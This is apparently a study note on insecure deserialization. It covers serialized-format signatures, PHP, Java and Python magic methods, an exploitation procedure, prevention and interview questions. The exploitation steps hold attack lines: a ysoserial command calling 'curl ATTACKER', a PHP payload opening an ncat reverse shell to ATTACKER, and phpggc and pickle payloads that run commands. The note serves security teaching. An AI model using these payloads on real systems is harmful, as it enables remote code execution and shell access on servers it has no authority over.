<!-- status: done -->
## WEB-SRV-04 · Insecure Deserialization {#web-srv-04}


> **Level** Advanced · **Prereqs** [Source→Sink](#web-fnd-03) · **Goal** turn an untrusted object into a gadget-chain RCE.  
> **Lab** [PortSwigger Web Security Academy](https://portswigger.net/web-security/deserialization)  
> **🔧 Payload bank** [Deserialization](#web-hunt-33)

> ⚠ **Lab / authorised use only — can modify data, run code, or disrupt service.** Use non-destructive proofs; never run in production.

### At a glance
**Definition:** the app deserializes attacker-controllable data. The attacker tampers with object fields and, when a suitable **gadget chain** of classes exists, triggers dangerous code during deserialization.
**Think of it like:** flat-pack furniture that arrives with an instruction sheet staff follow automatically on unboxing. A tampered box says "while assembling, also unlock the safe."
**Maps to:** the instruction sheet = serialized object bytes · tampered instructions = modified fields (`isAdmin=true`) or a gadget chain executed *during* deserialization.
**Placement:** OWASP **2025 A08 Software/Data Integrity Failures** (2021 A08; 2017 A8) · **CWE-502**

### How it works
Serialization converts an object into a storable/transmittable format; deserialization reconstructs it. The danger is that some formats carry **type + behaviour**, so rebuilding an attacker-controlled blob can set fields *and* trigger code through "magic" lifecycle methods.

**Recognising serialized data (by language)**

| Language | Signature | Magic methods abused |
|---|---|---|
| **PHP** | `O:4:"User":2:{...}`; array `a:` | `__wakeup`, `__destruct`, `__toString` (PHP Object Injection / POP chains) |
| **Java** | Base64 begins `rO0AB`; raw bytes `AC ED 00 05` | `readObject` + gadget libraries (Commons-Collections, Spring) |
| **Python** | `pickle` (often Base64); `c__builtin__` | `__reduce__` runs on `pickle.loads` |
| **Ruby / .NET / Node** | YAML, `BinaryFormatter`, `node-serialize` (`_$$ND_FUNC$$_`) | type confusion / function eval |

It appears in cookies, hidden fields, `ViewState`, API tokens and caches — Base64/hex that decodes to any signature above.

**PHP magic methods — the lifecycle hooks gadgets abuse [TryHackMe: Insecure Deserialisation room]:** `__sleep()` runs **before** serialization (returns the properties to keep); `__wakeup()` runs **on** deserialization (re-establishes resources); `__serialize()` / `__unserialize()` (PHP 7.4+) customise the two directions; `__destruct()` runs when the object is destroyed; `__toString()` runs when it's used as a string. Any of these on a reachable class is an execution trigger — the method body is fixed, but you control the **property values** it acts on.

**Reading a PHP serialized string [TryHackMe: Insecure Deserialisation room]:** `O:5:"Notes":3:{s:4:"user";s:5:"guest";s:4:"role";s:5:"guest";s:12:"isSubscribed";b:0;}` →
- `O:5:"Notes":3` = an **O**bject of class `Notes` with 3 properties; `s:4:"user"` = a **s**tring of length 4; `b:0` = a **b**oolean `false` (`i:` = int, `a:` = array). The class name is prefixed because PHP stores it so it knows which class to rebuild. Flip `isSubscribed` `b:0`→`b:1`, re-encode, resend → privilege bypass with no gadget needed.

**Real-world incidents [TryHackMe: Insecure Deserialisation room]:** Log4Shell **CVE-2021-44228** (Java/JNDI), Oracle WebLogic T3 **CVE-2015-4852**, Jenkins CLI Java deserialization **CVE-2016-0792** — all unauthenticated RCE via untrusted deserialization.

### Impact
From privilege escalation (tampering a role/quantity field) up to **remote code execution** via gadget chains.

### Where to look
Serialized blobs in cookies, hidden fields and tokens (`rO0`, `O:`, Base64 that decodes to objects).

### How to find it
**Black-box:** find where the app accepts serialized objects; modify a simple value first (`isAdmin` false→true, or change a data type) and observe — modifying serialized data types can bypass logic. **White-box:** review code for native deserialization of user input (`unserialize`, `readObject`, `pickle.loads`, `yaml.load`).

**Black-box tells [TryHackMe: Insecure Deserialisation room]:** error messages mentioning `unserialize()` or "Object deserialisation error"; Base64 cookie/field values that decode to a signature above; an ASP.NET **`__VIEWSTATE`** field; inconsistent behaviour when you tamper a cookie/POST value. Source-recovery trick: request a **`~` backup file** (e.g. `index.php~`) that editors/VCS leave behind, to read the class definitions you need for a gadget.

**Recognise the blob by its header [PayloadsAllTheThings].** Decode cookies/hidden fields/params and fingerprint the format, which tells you which gadget tool to reach for:

| Format | Hex header | Base64 starts with | Tell-tale |
|---|---|---|---|
| Java serialized | `AC ED 00 05` | `rO0` | → ysoserial |
| PHP serialized | `4F 3A` (`O:`) | `Tz` | prefixes `O:`/`a:`/`s:`/`i:` → phpggc |
| .NET ViewState | `FF 01` | `/w` | hidden `__VIEWSTATE` input → ysoserial.net |
| .NET BinaryFormatter | `00 01 00 00 00 FF FF FF FF` | `AAEAAAD` | long `FF FF FF FF` run |
| Python Pickle | `80 04 95` | `gASV` | opcodes `(lp0`, `S'…'` |
| Ruby Marshal | `04 08` | `BAgK` | starts `\x04\x08` |

### Exploitation SOP
1. **Attribute tampering (no gadget needed).** Decode the blob, flip a field (`isAdmin` false→true, `role`, a price/quantity), re-encode, resend. Changing a field's **data type** can also bypass loose comparisons (e.g. PHP `0==` string tricks).
2. **Magic-method / POP chains (PHP).** If an app-defined class has a dangerous `__wakeup`/`__destruct`, craft an object that triggers it on deserialize (PHP Object Injection). Chain several classes into a **POP chain** to reach RCE.
3. **Library gadget chains (RCE).** When a known vulnerable library is present, generate a ready-made chain:
   - **Java:** `ysoserial` — `java -jar ysoserial.jar CommonsCollections1 'curl ATTACKER' | base64`, then send as the serialized param (other payload types: `CommonsCollections1`, etc.).
   - **PHP:** `phpggc` — list chains with `phpggc -l` (filter by framework, e.g. `phpggc -l Laravel`), then `phpggc Monolog/RCE1 system id` (add `-b` for Base64). Preinstalled on the TryHackMe AttackBox at `/opt/phpggc`.
   - **Python:** a `__reduce__` returning `(os.system, ('id',))` pickled.
4. **Object injection without a library [TryHackMe: Insecure Deserialisation room].** If an app class has a magic method that acts on a property (e.g. `__wakeup()` runs `exec($this->command)`), build that object locally with your own value and send it — on deserialize the fixed method runs with your `command`:
   ```php
   class MaliciousUserData { public $command = 'ncat -nv ATTACKER 4444 -e /bin/sh'; }
   echo base64_encode(serialize(new MaliciousUserData()));   // paste into the vulnerable param
   ```
5. **Worked framework chain — Laravel CVE-2018-15133 [TryHackMe: Insecure Deserialisation room].** Laravel deserializes the `X-XSRF-TOKEN`. Exploit = **(a)** obtain the `APP_KEY`; **(b)** `phpggc Laravel/RCE3 system whoami -b` to build the chain; **(c)** encrypt the payload with the `APP_KEY` and POST it as `X-XSRF-TOKEN` → command output returns at the top of the response. (Each framework — Yii, CakePHP, Laravel — has its own encryption/routing, so a chain is framework-specific.)
6. **Confirm blind** via an out-of-band callback (DNS/HTTP) when no output returns.

### Vulnerable vs secure code
```python
pickle.loads(request.data)     # ❌ runs attacker instructions on load
json.loads(request.data)       # ✅ data-only
yaml.load(f, Loader=yaml.Loader)   # ❌
yaml.safe_load(f)                   # ✅
```

### Prevention
- **Best: do not deserialize untrusted data at all.** If you must exchange data, use a format without code execution — plain **JSON with a strict schema** — and never use native binary serialization on user input.
- Add **integrity checks** (digital signatures) so tampered objects are rejected; run deserialization at low privilege; keep libraries patched.

### Tools, commands & labs
**ysoserial** (Java), **ysoserial.net** (.NET `ViewState`/`BinaryFormatter`), **phpggc** (PHP POP chains; `/opt/phpggc` on the AttackBox), **GadgetProbe** / **Java Deserialization Scanner** (Burp) to fingerprint libraries, **Freddy** (Burp). Burp Repeater to tamper blobs; a callback host for blind confirmation. PortSwigger deserialization labs; **TryHackMe *Insecure Deserialisation* room** (PHP cookie tamper, PHP object injection → reverse shell, Laravel CVE-2018-15133 via PHPGGC); `XSS_and_Deserialization_Explained.md`.

### Interview Q&A
**Q: Stored XSS and insecure deserialization both "run on open" — same family?** "No. XSS runs **JavaScript in the victim's browser** and attacks users (Injection family); deserialization runs **server code on your server** and attacks the machine — usually RCE (Integrity-Failures family). Different *where* and *who*. One poisons the dining room, the other seizes the kitchen."

**Q: How do you fix it?** "Don't deserialize untrusted data. Use JSON with a schema, sign the data so tampering is rejected, deserialize at low privilege, and patch libraries."

### Revision box
- Insecure deserialization = rebuild an object from attacker bytes → tamper fields or gadget-chain RCE (CWE-502).
- Blobs: PHP `O:`, Java `rO0`/`AC ED 00 05`, Python `pickle`, .NET `ViewState`, node `_$$ND_FUNC$$_`.
- Magic methods: PHP `__wakeup`/`__destruct` (POP chain), Java `readObject`, Python `__reduce__`.
- Tools: **ysoserial** (Java), **ysoserial.net** (.NET), **phpggc** (PHP); GadgetProbe to fingerprint.
- Fix: **don't deserialize untrusted data**; JSON + schema; sign; least privilege; patch gadget libraries.

☐ Serialized blob in a cookie/field/token? ☐ Tampering a field changes behaviour? ☐ Gadget chain for the library? ☐ Switched to signed JSON + schema?

### Common mistakes & conflicts
- Treating `pickle`/`yaml.load`/`readObject` on user input as safe.
- Relying on obfuscation instead of integrity signatures.

### Related topics
[WEB-CLI-01 · XSS](#web-cli-01) (the "runs on open" contrast) · [WEB-INJ-06 · SSTI](#web-inj-06) · [WEB-IAM-04 · JWT](#web-iam-04) (another signed-token tamper surface)

### Sources
Web_Security_Complete_Reference.docx (ch.19) · XSS_and_Deserialization_Explained.md · Web_Security_SUPER_Study_Note.md (§17) · AppSec_SUPER_Study_Note.md (§5 Family B, §18 #17) · [PayloadsAllTheThings] *Insecure Deserialization* (format-identifier header table, POP-gadget definition, per-language tooling) · [TryHackMe: Insecure Deserialisation room] (PHP magic methods, serialized-string format, `~` backup trick, object injection, PHPGGC/ysoserial, Laravel CVE-2018-15133, real incidents)
